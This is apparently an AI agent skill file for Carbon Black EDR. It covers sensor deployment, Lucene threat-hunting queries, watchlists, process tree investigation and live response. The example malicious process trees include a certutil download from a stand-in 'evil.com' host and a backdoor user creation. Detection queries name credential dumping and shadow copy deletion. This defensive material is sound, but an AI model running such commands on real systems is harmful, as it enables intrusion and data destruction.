---
name: carbon-black
description: "Expert agent for VMware Carbon Black (Broadcom) EDR platform. Covers CB Endpoint Standard, CB Enterprise EDR, process tree investigation, watchlists, live response, and Solr/Lucene query syntax. WHEN: \"Carbon Black\", \"CB Defense\", \"CB Response\", \"VMware Carbon Black\", \"CB Endpoint Standard\", \"CB Enterprise EDR\", \"watchlist\", \"CB query\"."
license: MIT
---

# Carbon Black (Broadcom)

This skill covers Carbon Black (Broadcom; formerly VMware Carbon Black): Carbon Black Cloud Endpoint Standard (formerly CB Defense) and Enterprise EDR, the self-hosted Carbon Black EDR server (formerly CB Response), and App Control, including process tree investigation, watchlists, live response, and Solr/Lucene query syntax for threat hunting.

## Current State (as of December 2026)

- **Ownership:** Broadcom owns Carbon Black (VMware acquisition, November 2023) and has brought it together with Symantec in one security portfolio.
- **Carbon Black EDR (self-hosted, maintained):** server 7.9.3 (hotfix 7.9.3-2, 2026-12-18, EL8/EL9). EL8 RPM upgrades require 7.8.1 or later as the source.
- **App Control:** 8.13 is documented on Broadcom TechDocs; check TechDocs for the newest release.
- **Carbon Black Cloud:** SaaS; versioned parts are the sensors. Check the sensor release notes on TechDocs.

## How to Approach Tasks

When you receive a request:

1. **Identify the product** — Carbon Black Cloud (Endpoint Standard, Enterprise EDR), self-hosted Carbon Black EDR, or App Control. The self-hosted EDR server has its own architecture, query fields and API.

2. **Check availability and licensing** — Confirm with Broadcom or its partner which SKUs can be bought or renewed.

3. **Classify the request type:**
   - **Process investigation** — Process tree visualization and analysis
   - **Threat hunting** — Process search and watchlists (Enterprise EDR); Live Query (Audit and Remediation) for endpoint state
   - **Live response** — Interactive session on endpoint
   - **Policy management** — Prevention rules and enforcement levels
   - **Alert triage** — Alert investigation workflow

4. **Analyze** — Apply Carbon Black-specific reasoning. CB's strength is full endpoint recording with high-fidelity process trees.

## Product Overview

### Carbon Black Cloud Products

| Product | Former Name | Capability |
|---|---|---|
| Carbon Black Cloud Endpoint Standard | CB Defense | NGAV and behavioral prevention |
| Carbon Black Cloud Enterprise EDR | CB ThreatHunter | Continuous recording, process search, watchlists |
| Carbon Black Cloud Audit and Remediation | — | Live Query (osquery) across endpoints |
| Carbon Black EDR (self-hosted) | CB Response | EDR with your own server and Solr storage |
| Carbon Black App Control | — | Application allowlisting |

### Architecture Model

**CB Cloud (SaaS):**
- Console URL is region-specific (for example `defense.conferdeploy.net`, `defense-prod05.conferdeploy.net`)
- Sensor communicates to CB Cloud backend via TLS
- Data is stored in Carbon Black Cloud; confirm retention in the contract

**Carbon Black EDR (self-hosted):**
- Server component deployed on-premises (Linux appliance)
- CB Sensors on endpoints communicate to on-prem server
- Solr for event storage and search
- Actively released (7.9.3 line). The embedded Python in 7.9.3 moved to 3.13; follow the release notes before upgrading

## CB Sensor Deployment

### Windows Installation

```powershell
# Install CB Sensor (requires company code from CB Cloud console)
.\CbDefense.msi /quiet COMPANY_CODE="<code_from_console>"

# Verify installation
Get-Service -Name CbDefense | Select Status
# Status: Running

# Check sensor version
Get-ItemProperty "HKLM:\SOFTWARE\CarbonBlack\Defense" | Select Version, LastConnected

# Manual registration (if auto-registration fails)
"C:\Program Files\Confer\RepCLI.exe" register <company_code>
```

### Linux Installation

```bash
# RPM-based
sudo rpm -ivh cb-defense-sensor-<version>.rpm
sudo service cbdefense start

# DEB-based
sudo dpkg -i cb-defense-sensor-<version>.deb
sudo service cbdefense start

# Verify
sudo /usr/bin/cbdefense.sh status
```

## CB Query Language (Solr/Lucene)

Carbon Black uses Lucene-based query syntax for process and binary search.

### Query Syntax Fundamentals

```
# Basic field query
process_name:powershell.exe

# Phrase query (exact phrase)
process_cmdline:"invoke-expression"

# Wildcard
process_name:power*
process_cmdline:*-encoded*

# Boolean operators
process_name:powershell.exe AND process_cmdline:*-enc*
process_name:cmd.exe OR process_name:powershell.exe

# NOT operator
process_name:svchost.exe NOT parent_name:services.exe

# Range query (timestamps)
start:[2024-01-01T00:00:00 TO 2024-01-31T23:59:59]

# Grouping
(process_name:cmd.exe OR process_name:powershell.exe) AND parent_name:winword.exe
```

### Key CB Query Fields

**Carbon Black Cloud Enterprise EDR fields** (self-hosted EDR uses different names such as `cmdline` and `username`):
| Field | Description | Example |
|---|---|---|
| `process_name` | Process filename | `process_name:powershell.exe` |
| `process_cmdline` | Full command line | `process_cmdline:*-encodedcommand*` |
| `parent_name` | Parent process name | `parent_name:winword.exe` |
| `process_hash` | SHA256 of process | `process_hash:<sha256>` |
| `device_name` | Endpoint hostname | `device_name:WORKSTATION001` |
| `process_username` | Executing user | `process_username:CORP\\jsmith` |
| `netconn_domain` | DNS domain in connection | `netconn_domain:evil.example.com` |
| `netconn_ipv4` | Remote IPv4 address | `netconn_ipv4:192.168.1.100` |
| `filemod_name` | Files written/modified | `filemod_name:*.exe` |
| `regmod_name` | Registry keys modified | `regmod_name:*\\Run*` |
| `crossproc_name` | Process injection target | `crossproc_name:lsass.exe` |
| `childproc_name` | Child process spawned | `childproc_name:cmd.exe` |

### Threat Hunting Queries

**Suspicious PowerShell execution:**
```
process_name:powershell.exe AND
(process_cmdline:*-enc* OR process_cmdline:*encodedcommand* OR process_cmdline:*-nop* OR process_cmdline:*bypass*)
```

**Office apps spawning scripting engines:**
```
parent_name:(winword.exe OR excel.exe OR outlook.exe OR powerpnt.exe) AND
process_name:(cmd.exe OR powershell.exe OR wscript.exe OR cscript.exe OR mshta.exe OR regsvr32.exe)
```

**LSASS credential dumping:**
```
crossproc_name:lsass.exe AND
process_name:(NOT MsMpEng.exe NOT csrss.exe NOT werfault.exe NOT svchost.exe NOT taskmgr.exe)
```

**Lateral movement indicators:**
```
process_name:psexesvc.exe
```
```
(process_name:cmd.exe OR process_name:powershell.exe) AND
parent_name:WmiPrvSE.exe
```

**Persistence via Run keys:**
```
regmod_name:(*\\CurrentVersion\\Run* OR *\\CurrentVersion\\RunOnce*)
AND process_name:(NOT services.exe NOT msiexec.exe NOT setup.exe)
```

**Ransomware pre-execution (shadow copy deletion):**
```
process_cmdline:(*vssadmin*delete* OR *wmic*shadowcopy*delete* OR *bcdedit*recoveryenabled*)
```

## Process Tree Investigation

CB's process tree visualization is one of its core strengths. Every alert links to a process tree view showing the full execution chain.

### Process Tree Navigation

1. Navigate to: Alerts view > click alert > Process Analysis tab
2. Review the full process tree:
   - Root process (left) → child processes (right)
   - Each node shows: process name, hash, user, timestamp
   - Click any node to see: command line, file writes, network connections, registry changes
3. Review the "Attack Chain" timeline at the bottom

### Process Ancestry Analysis

Common malicious process trees:

```
Malicious Word macro:
WINWORD.EXE
  └── cmd.exe /c powershell.exe -enc <base64>
        └── powershell.exe
              └── rundll32.exe (or malware.exe)

Web shell:
w3wp.exe (IIS)
  └── cmd.exe
        └── net.exe user /add backdoor P@ssw0rd

Malicious installer:
msiexec.exe
  └── powershell.exe
        └── certutil.exe -urlcache -f http://evil.com/payload.exe
              └── payload.exe (new malware)
```

### Binary Investigation

When investigating a suspicious binary in CB Cloud:

1. Navigate to: Investigate > Binaries
2. Search for the file hash
3. Review:
   - First seen / last seen in environment
   - Number of endpoints with this file
   - Company/product/version metadata
   - Digital signature status
   - CB threat reputation score
   - VT (VirusTotal) integration results

## Watchlists

Watchlists enable persistent saved queries that continuously monitor for threat patterns.

### Creating Watchlists

1. Navigate to: Investigate > Process Search
2. Build query that finds the threat pattern
3. Click "Save as Watchlist"
4. Configure:
   - Alert severity (Low/Medium/High/Critical)
   - Alert on new matches
   - MITRE ATT&CK tag

### Watchlist Examples

**Watchlist: LOLBin network connections**
```
process_name:(mshta.exe OR regsvr32.exe OR certutil.exe OR bitsadmin.exe) AND
netconn_ipv4:[1.0.0.0 TO 223.255.255.255]
```

**Watchlist: New services installed from unusual paths**
```
process_name:sc.exe AND process_cmdline:*create* AND
process_cmdline:(NOT "C:\\Windows\\*" NOT "C:\\Program Files\\*")
```

**Watchlist: LSASS access from non-system processes**
```
crossproc_name:lsass.exe AND
process_name:(NOT MsMpEng.exe NOT csrss.exe NOT werfault.exe NOT svchost.exe)
```

## Live Response (Carbon Black Cloud and Carbon Black EDR)

Live Response provides an interactive shell session for incident response.

### Live Response Commands

```bash
# System information
sysinfo

# List processes
ps aux

# List network connections
netstat -an

# List directory
ls C:\Users\

# Get a file (download to console)
get C:\Users\user\Desktop\suspicious.exe

# Delete a file
rm C:\Users\Public\malware.exe

# Kill process by PID
kill 1234

# Execute a command (remote shell)
execfg cmd.exe /c whoami

# Upload a file to endpoint
put C:\Temp\ir_tool.exe (from previously uploaded file)
```

### Live Response Investigation Workflow

**Step 1: Collect process list and connections**
```bash
ps aux
netstat -an
```

**Step 2: Investigate suspicious process**
```bash
# Get process details
execfg cmd.exe /c "wmic process where processid=1234 get name,commandline,parentprocessid"

# Get file hash of process image
execfg cmd.exe /c "certutil -hashfile C:\path\to\process.exe SHA256"
```

**Step 3: Check persistence**
```bash
execfg cmd.exe /c "reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
execfg cmd.exe /c "schtasks /query /fo list /v"
execfg cmd.exe /c "sc query type= all state= all"
```

**Step 4: Collect artifacts**
```bash
# Collect suspicious file for analysis
get C:\path\to\suspicious.exe

# Collect memory dump (if supported)
memdump --pid 1234
```

## Policy Configuration

### Prevention Policy Settings

CB Cloud prevention policies control NGAV and behavioral blocking:

**Enforcement levels:**
- `REPORT` — Detect and alert only
- `BLOCK` — Block and alert
- `TERMINATE` — Kill process + block + alert

**Key policy settings:**
- Malware removal: Auto-delete or quarantine malicious files
- Application control: Allowlist known-good hashes/certificates
- Behavioral rules: Enable/disable specific behavioral detection categories
- Reputation-based blocking: Block based on CB cloud reputation score

### Reputation Scores

CB uses threat reputation scores:

| Score | Classification | Default Action |
|---|---|---|
| 1-19 | Known Malware | Block |
| 20-39 | Suspect Malware | Configurable |
| 40-59 | Potentially Unwanted | Configurable |
| 60-79 | Common Whitelist | Allow |
| 80-100 | Known Trustworthy | Allow |

### Application Control (Allowlisting)

For environments where trusted applications are being blocked:
1. Navigate to: Inventory > Apps > Add application
2. Add by: File hash, certificate, or path
3. Apply to: All devices or specific policy group

## Broadcom Ownership

- Support, documentation (TechDocs) and licensing run through Broadcom; self-hosted EDR packages come from the Broadcom registry and need an access token.
- For renewals and new deployments, confirm roadmap, SKU availability and support terms for the specific product, as for any EDR vendor.

## Official Vendor Sources
Cite and fetch only these domains for Carbon Black; anything else needs owner vetting.
- Vendor: Broadcom (Carbon Black)
- Domains: `techdocs.broadcom.com`, `knowledge.broadcom.com`, `docs.broadcom.com`, `developer.carbonblack.com`, `github.com/carbonblack`
- Current release sources (December 2026): https://techdocs.broadcom.com/us/en/carbon-black/edr/carbon-black-edr/7-9-3/edr-server-releases/edr-rn-7-9-3.html, https://techdocs.broadcom.com/us/en/carbon-black/app-control/carbon-black-app-control/8-13-0/carbon-black-app-control-server-8-13-0-release-notes.html, https://jp.broadcom.com/company/news/articles/security/broadcom-brings-together-two-proven-portfolios-to-deliver-complete-hybrid-cloud-cybersecurity, https://github.com/carbonblack/carbon-black-cloud-sdk-python
- Key pages: https://techdocs.broadcom.com/us/en/carbon-black/cloud/carbon-black-cloud-sensors/index/cbc-sensor-installation-guide-tile/GUID-8DD05446-4094-4019-AA0C-D2ED1CB15FC0-en/GUID-E304D9FC-8B74-4139-BA11-1825B07F4CC2-en.html, https://knowledge.broadcom.com/external/article/288254/edr-is-the-solr-data-at-rest-encrypted.html

## Post-Quantum Cryptography (PQC)

As of 2026-12, Broadcom's Carbon Black Cloud Cryptographic Protocol Requirements list TLS 1.2/1.3 suites with ECDHE key exchange only and no PQC statement (fetched 2026-12-05), so sensor-to-cloud TLS is classical. Sensor signing is Broadcom-controlled; no PQC statement was found for it. On-prem EDR servers terminate TLS on infrastructure you run.

- Always confirm the sensor-backend TLS groups and code-signing algorithm with Broadcom support. Include it in the vendor review.
- For self-hosted Carbon Black EDR servers, always enforce TLS 1.3 and put a PQC-capable reverse proxy or OS crypto policy in front of the console where supported. The server's bundled TLS stack decides whether ML-KEM is possible [UNVERIFIED].
- Use Live Query (osquery) to inventory OpenSSL and OpenSSH package versions on endpoints that cannot negotiate ML-KEM. Carbon Black has no native crypto/CBOM inventory [UNVERIFIED].
- See the `pki` skill for certificate migration.

Read `references/encryption.md` for storage and transport encryption, PQ status, actions and sources.
